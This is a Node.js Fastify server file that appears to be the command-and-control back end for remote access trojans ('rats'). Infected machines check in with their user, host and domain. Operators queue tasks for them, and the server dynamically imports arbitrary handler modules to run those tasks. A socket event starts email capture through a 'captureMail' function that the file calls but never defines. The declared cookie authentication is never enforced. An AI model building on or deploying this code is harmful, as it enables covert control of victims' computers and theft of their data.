import fs from "fs"
import stream from "stream"
import dateFormat from "dateformat/lib/dateformat.js"
import Fastify from 'fastify'
import fastify_oas from 'fastify-oas'
import fastify_cookie from 'fastify-cookie'
import fastify_io from 'fastify-socket.io'
const fastify = Fastify({
  logger: false,
  bodyLimit: 19922944
})

//add a wildcard type handler for all unsupported types
fastify.addContentTypeParser('*', function (req, payload, done) {
  var data = ''
  payload.on('data', chunk => { data += chunk })
  payload.on('end', () => {
    done(null, data)
  })
})

fastify.register(fastify_io, {})
fastify.register(fastify_cookie)

// Import Swagger Options
import swagger from './swagger.js'

// Register Swagger
//New Open API Standard
fastify.register(fastify_oas, swagger)

//database setup
import Database from 'better-sqlite3'
import { resolve } from "path"
global.db = new Database('./db/nest.db', { verbose: console.log })

let implant_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS implants (
    id TEXT PRIMARY KEY,
    code TEXT,
    language TEXT,
    task_type TEXT
  )
`)
implant_setup.run()

let rat_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS rats (
    id TEXT PRIMARY KEY,
    imp_id TEXT,
    domain TEXT,
    host TEXT,
    user TEXT,
    first_seen INTEGER,
    last_seen INTEGER
  )
`)
rat_setup.run()

let task_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS tasks (
    id TEXT PRIMARY KEY,
    rat_id TEXT,
    module_id TEXT,
    task_handler TEXT,
    parameters TEXT,
    output TEXT,
    scheduled_at INTEGER,
    retrieved_at INTEGER,
    completed_at INTEGER
  )
`)
task_setup.run()

//set up modules table
let modules_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS modules (
    id TEXT PRIMARY KEY,
    name TEXT,
    task_type TEXT,
    task_handler TEXT,
    description TEXT,
    parameters TEXT,
    author TEXT
  )`)
modules_setup.run()

//Create object to store active implant handlers
global.active_implant_handlers = {}

fastify.route({
  method: ['GET'],
  url: '/api/rats',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of active RATs',
    tags: ['Rat'],
    summary: 'get a list of active RATs',
    response: {
      200: {
        description: 'Successful response',
        type: 'array'
      }
    }
  },
  handler: async function (req, reply) {
    //Get a list of active RATs that have been seen in the last 15 minutes
    let rats = db.prepare(`SELECT * FROM rats WHERE last_seen > ?`).all(Date.now() - 15 * 60 * 1000)  //15 minutes
    reply.type('application/json').send(rats)
  }
})

fastify.route({
  method: ['GET'],
  url: '/api/rats/:rat_info/get_task',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of active RATs',
    tags: ['Rat'],
    summary: 'get a list of active RATs',
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    let rat_info = Buffer.from(req.params.rat_info, 'base64').toString('utf8')
    let rat_id = rat_info.split(':')[0]
    let imp_id = rat_info.split(':')[1]
    let user = rat_info.split(':')[2]
    let host = rat_info.split(':')[3]
    let domain = rat_info.split(':')[4]
    console.log(rat_id)
    //Check if rat already exists
    let rat_check = db.prepare(`SELECT * FROM rats WHERE id = $rat_id`)
    let rat_check_result = rat_check.get({ rat_id })
    if (rat_check_result) {
      //Update last seen
      let rat_update = db.prepare(`UPDATE rats SET last_seen = $last_seen WHERE id = $rat_id`)
      rat_update.run({ rat_id, last_seen: Date.now() })
      //Check if the rat has a task waiting
      let get_current_task = db.prepare(`SELECT id, task_handler, parameters FROM tasks WHERE completed_at=0 AND rat_id=$rat_id`)
      let current_task = get_current_task.get({ rat_id: rat_id })
      if (current_task != undefined) {
        let task_id = current_task.id
        console.log(current_task)
        //update task to retrieved
        let task_update = db.prepare(`UPDATE tasks SET retrieved_at = $retrieved_at WHERE id = $task_id`)
        task_update.run({ task_id, retrieved_at: Date.now() })
        //Pass execution to task handler
        let {TaskHandler} = await import(current_task.task_handler)
        active_implant_handlers[task_id] = new TaskHandler(current_task)
        active_implant_handlers[task_id].getTask(req, reply)
      } else {
        reply.type('text/plain').send('')
      }
    } else {
      //Create new rat in the DB
      let new_rat = db.prepare(`INSERT INTO rats (id, imp_id, domain, host, user, first_seen, last_seen) VALUES ($rat_id, $imp_id, $domain, $host, $user, $first_seen, $last_seen)`)
      let first_seen = new Date().getTime()
      let last_seen = first_seen
      new_rat.run({ rat_id, imp_id, domain, host, user, first_seen, last_seen })
      console.log(`New rat ${rat_info}`)
      reply.type('text/plain').send('')
    }
  }
})

fastify.route({
  method: ['POST'],
  url: '/api/rats/:rat_id/add_task',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Add a task for a RAT',
    tags: ['Rat','Task'],
    summary: 'schedule a task for a RAT',
    body: {
      type: 'object',
      properties: {
        task_handler: { type: 'string' },
        parameters: { type: 'object' }
      }
    },
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    let task_id = Math.random().toString(36).slice(2).substring(0, 6)
    let rat_id = req.params.rat_id;
    let new_task = req.body
    let add_task = db.prepare(`
      INSERT INTO tasks (id, rat_id, module_id, task_handler, parameters, scheduled_at, retrieved_at, completed_at) 
      VALUES ($id, $rat_id, $module_id, $task_handler, $parameters, $scheduled_at, $retrieved_at, $completed_at)
  `)
    add_task.run({
      id: task_id,
      rat_id: rat_id,
      module_id: 'stub',
      task_handler: new_task.task_handler,
      parameters: JSON.stringify(new_task.parameters),
      scheduled_at: Date.now(),
      retrieved_at: 0,
      completed_at: 0
    })
    reply.type('text/plain').send('added task')
  }
})

fastify.route({
  method: ['POST'],
  url: '/api/tasks/:task_id/task_io',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Send a task output to the server, and potentially send additional data',
    tags: ['Task'],
    summary: 'Maintain IO for an active Task',
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    let task_id = req.params.task_id;
    let task_handler = active_implant_handlers[task_id]
    if (task_handler) {
      task_handler.taskIO(req, reply)
    }
    else {
      reply.type('text/plain').send('')
    }
  }
})

//API route to get list of modules by task type
fastify.route({
  method: ['GET'],
  url: '/api/modules/:task_type',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of modules by task type',
    tags: ['Module'],
    summary: 'get a list of modules by task type',
    response: {
      200: {
        description: 'Successful response',
        type: 'array',
        items: {
          type: 'object',
          properties: {
            name: { type: 'string' },
            task_hander_path: { type: 'string' },
            manifest_path: { type: 'string' }
          }
        }
      }
    }
  },
  handler: async function (req, reply) {
    let task_type = req.params.task_type
    let get_modules = db.prepare(`SELECT * FROM modules WHERE task_type = $task_type`)
    let modules = get_modules.all({ task_type })
    reply.type('application/json').send(modules)
  }
})

fastify.ready(function (err) {
  if (err) throw err
  fastify.io.on('connect', function (socket) {
    console.info('Socket connected!', socket.id)
    socket.on("capture_email", function (data) {
      console.log("capturing email")
      captureMail(fastify.io)
      fastify.io.emit("capture_started", {})
    })
  })
})

// Run the server!
const start = async () => {
  fastify.listen(1337, (err) => {
    if (err) {
      fastify.log.error(err)
      process.exit(1)
    }
    console.log(`server listening on ${fastify.server.address().port}`)
  })
}
start()
